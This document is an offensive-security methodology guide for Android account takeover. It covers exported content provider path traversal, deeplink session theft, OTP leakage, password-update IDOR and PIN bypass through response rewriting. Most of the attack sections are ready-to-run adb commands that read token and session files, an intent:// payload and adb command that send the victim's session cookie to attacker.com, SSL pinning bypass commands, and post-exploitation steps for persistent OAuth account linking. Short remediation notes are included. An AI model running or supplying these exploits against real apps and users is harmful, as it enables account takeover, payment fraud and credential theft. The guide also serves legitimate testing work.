# Android Mobile App Authentication Bypass

## Overview

Android apps expose recurring ATO attack surfaces: exported Content Providers with path traversal enabling session file theft, exported Activities accepting attacker-controlled deeplink params + appending session creds to URL, API endpoints leaking OTP in HTTP response bodies, IDOR on password update endpoints keyed only on user-supplied identifier, PIN/step-up auth flows relying on client-side response code interpretation. Discoverable by decompiling APK, reviewing manifest, intercepting API traffic via mobile proxy.

---

## Indicators

- `AndroidManifest.xml` has `android:exported="true"` on Provider/Activity
- `openFile()` passes `uri.getPath()` directly to `new File()` without sanitization
- Exported Activity handles custom URL scheme + accepts redirect URL from intent extras
- Forgot-password API response body contains `otp_code`, `token`
- Password update endpoint accepts `mobile`, `email`, `user_id` with no session binding
- API responses contain numeric `return_code`/`status_code` app branches on
- Traffic interceptable without SSL error (no pinning, or bypassable with objection)

---

## Variant 1: Exported Content Provider with Path Traversal — Session File Theft

### Vulnerability

Exported Provider with `android:exported="true"` accessible by any app on device. `openFile()` passing `uri.getPath()` to `File` constructor without sanitization → caller traverses arbitrary files in app sandbox.

### Discovery

```bash
# Decompile the APK
jadx -d output_dir target.apk
# or
apktool d target.apk -o output_dir

# Search for exported providers in the manifest
grep -A5 'exported="true"' output_dir/AndroidManifest.xml | grep -i provider
```

```xml
<!-- Vulnerable AndroidManifest.xml pattern -->
<provider
    android:name="com.target.app.FileProvider"
    android:authorities="com.target.app.provider"
    android:exported="true" />
```

### Vulnerable Code Pattern

```java
// Vulnerable: URI path used directly without sanitization
@Override
public ParcelFileDescriptor openFile(Uri uri, String mode) {
    String path = uri.getPath();          // attacker-controlled
    File file = new File(path);           // no canonicalization
    return ParcelFileDescriptor.open(file, ParcelFileDescriptor.MODE_READ_ONLY);
}
```

### Exploitation via ADB (Testing)

```bash
# Read session token file via exported content provider
adb shell content read \
  --uri "content://com.target.app.provider/../../../shared_prefs/auth_token.xml"

# Read authentication database
adb shell content read \
  --uri "content://com.target.app.provider/../../../databases/sessions.db"
```

### Target Files Containing Auth Material

```
shared_prefs/auth_token.xml
shared_prefs/com.target.app_preferences.xml
databases/sessions.db
databases/app.db
files/user_credentials
files/token_cache
```

### Scale Pattern

Same Provider implementation frequently copy-pasted across company's app portfolio. Finding vuln in one warrants checking all related apps.

### Remediation

- Set `android:exported="false"` on Providers not for inter-app use
- Validate + canonicalize URI path in `openFile()` — reject paths outside designated dir
- Use `File.getCanonicalPath()`, verify result starts with expected base path

---

## Variant 2: Exported Activity Appending Session Cookie to Attacker-Controlled Deeplink

### Vulnerability

Exported Activity with custom URL scheme intent filter reads redirect URL from intent extras, appends session cookie as query param before opening URL in Custom Tab/WebView. Any app/web page invokes activity with attacker URL → session cookie sent to attacker server.

### Discovery

```bash
grep -B2 -A15 'android:exported="true"' output_dir/AndroidManifest.xml \
  | grep -A10 'android.intent.action.VIEW'
```

### Vulnerable Code Pattern

```java
// Vulnerable: attacker-controlled URL receives session cookie as query parameter
@Override
protected void onNewIntent(Intent intent) {
    String redirectUrl = intent.getStringExtra("EXTRA_REDIRECT_URL"); // attacker-controlled
    String sessionCookie = getSessionCookie();
    String finalUrl = redirectUrl + "?session=" + sessionCookie;      // cookie leaked
    CustomTabsIntent.Builder builder = new CustomTabsIntent.Builder();
    builder.build().launchUrl(this, Uri.parse(finalUrl));
}
```

### Exploitation via Web Page (intent:// URI)

```html
<!-- Victim taps this link on a device with the target app installed -->
<a href="intent://externalAuthentication#Intent;
  scheme=targetapp;
  package=com.target.app;
  component=com.target.app.ExternalAuthLoginActivity;
  action=android.intent.action.VIEW;
  S.ExternalAuthLoginActivity.EXTRA_REDIRECT_URL=https://attacker.com;
  end">Click here</a>
```

### Exploitation via ADB (Testing)

```bash
adb shell am start \
  -a android.intent.action.VIEW \
  -d "targetapp://externalAuthentication" \
  -n com.target.app/.ExternalAuthLoginActivity \
  --es EXTRA_REDIRECT_URL "https://attacker.com"
```

### Post-Exploitation: Persistent Account Linking

After stealing cookie + logging in via web app, link attacker OAuth account to victim's. Persistent login independent of stolen cookie:

```
1. Steal session cookie via deeplink
2. Log in to web app using stolen cookie
3. Navigate to account settings → "Connected accounts"
4. Link attacker's Google/Apple account to the victim's account
5. Cookie can now expire — attacker retains access via linked OAuth
```

### Remediation

- Validate redirect URL against allowlist before appending creds
- Don't append session tokens to URLs — use secure cookies

---

## Variant 3: OTP Leaked in HTTP Response Body

### SSL Pinning Bypass (objection / Frida)

```bash
# Bypass SSL pinning on a running app
objection --gadget com.target.app explore
# In the objection REPL:
android sslpinning disable

# Alternative: Frida-based bypass
frida -U -f com.target.app --no-pause -l ssl_pinning_bypass.js
```

### Vulnerable API Pattern

```http
POST /api/otp_password?countrycode=1&mobile=5551234567 HTTP/1.1
Host: api.target.example.com
Content-Type: application/json

{}
```

```json
HTTP/1.1 200 OK
{
  "status": "success",
  "message": null,
  "otp_code": "847291"
}
```

### OTP Field Names to Look For

```
otp_code    otp       token      code        pin
secret      hash      key        verification_code
reset_code  temp_pass one_time_password
```

---

## Variant 4: IDOR on Password Update Endpoint — Mobile Number as Sole Identifier

### Vulnerable API Pattern

```http
POST /api/update_password?password=NewPass123&mobile=5559876543 HTTP/1.1
Host: api.target.example.com
Content-Type: application/json

{}
```

```json
HTTP/1.1 200 OK
{"status": "success", "message": "Password updated successfully"}
```

No `Authorization` header, session token, or OTP binding validated — only `mobile`.

### IDOR Parameter Variations to Test

```
mobile          phone           phone_number    msisdn
email           user_id         account_id      id
username        uid             cid
```

---

## Variant 5: PIN Bypass via Response Code Manipulation

App sends PIN to server, uses `return_code` to determine proceed. No server-side enforcement on subsequent action.

### Failure Response (before manipulation)

```json
{
  "return_code": 20017,
  "message": "PIN verification failed"
}
```

### Modified Response (after manipulation)

```json
{
  "return_code": 10000,
  "message": "PIN verification failed"
}
```

### Exploit Steps

1. Configure Caido proxy on Android device
2. Enter incorrect PIN — intercept response
3. ID failure `return_code` (e.g., `20017`)
4. ID success `return_code` via legit successful op (e.g., `10000`)
5. Use Caido's Match-and-Replace:
   - Match: `"return_code": 20017`
   - Replace: `"return_code": 10000`
6. Forward — app proceeds as authenticated

### Success Code Patterns to Try

```
0       1       10000   200
"success"   "true"   "ok"   "1"
```

### Impact Scenarios

- **Payment bypass**: initiate transfers without account PIN
- **Phone number change**: change registered phone → full ATO (attacker receives all OTPs)
- **Step-up auth bypass**: bypass any action gated behind re-auth

### Applicable Patterns

```
Payment PINs            OTP verification         2FA confirmation
Biometric auth results  Step-up authentication   Withdrawal limits
Account unlock          Parental controls
```

---

## Validation

### Confirming Content Provider Path Traversal

```bash
adb shell content read --uri "content://com.target.app.provider/../../../shared_prefs/auth_token.xml"
# Vulnerable: file contents returned
# Fixed: SecurityException or empty response
```

### Confirming Deeplink Session Theft

```bash
adb shell am start \
  -a android.intent.action.VIEW \
  -d "targetapp://externalAuthentication" \
  -n com.target.app/.SuspectActivity \
  --es EXTRA_REDIRECT_URL "https://attacker.com"
# Verify: check attacker.com server logs for incoming request with session parameter
```

### Confirming IDOR on Password Update

```bash
# Replay password update request with victim mobile number in Caido Replay
# Confirm: HTTP 200 + success status for a mobile number you do not own
# Verify: attempt to log in with the new password on the victim's account
```

---

## Key Takeaways

- **Exported Content Providers** must be unexported or canonicalize/validate URI path — `uri.getPath()` directly to `new File()` always vulnerable
- **Exported Activities** opening URLs must validate targets against allowlist — never append session creds to attacker URL
- **OTPs must not appear in API responses** — server-side gen + validate, never echo
- **Password update endpoints** must bind authz to authenticated session, not parameter in body
- **Response code manipulation** possible wherever server enforcement absent post-verdict
- **SSL pinning** bypassed with `objection` (`android sslpinning disable`) or Frida — not security control
- **Same bug in one app often present across portfolio** — check related apps with similar codebases
- **Deeplink ATO via web page** requires only one tap — no app install, no cred phishing
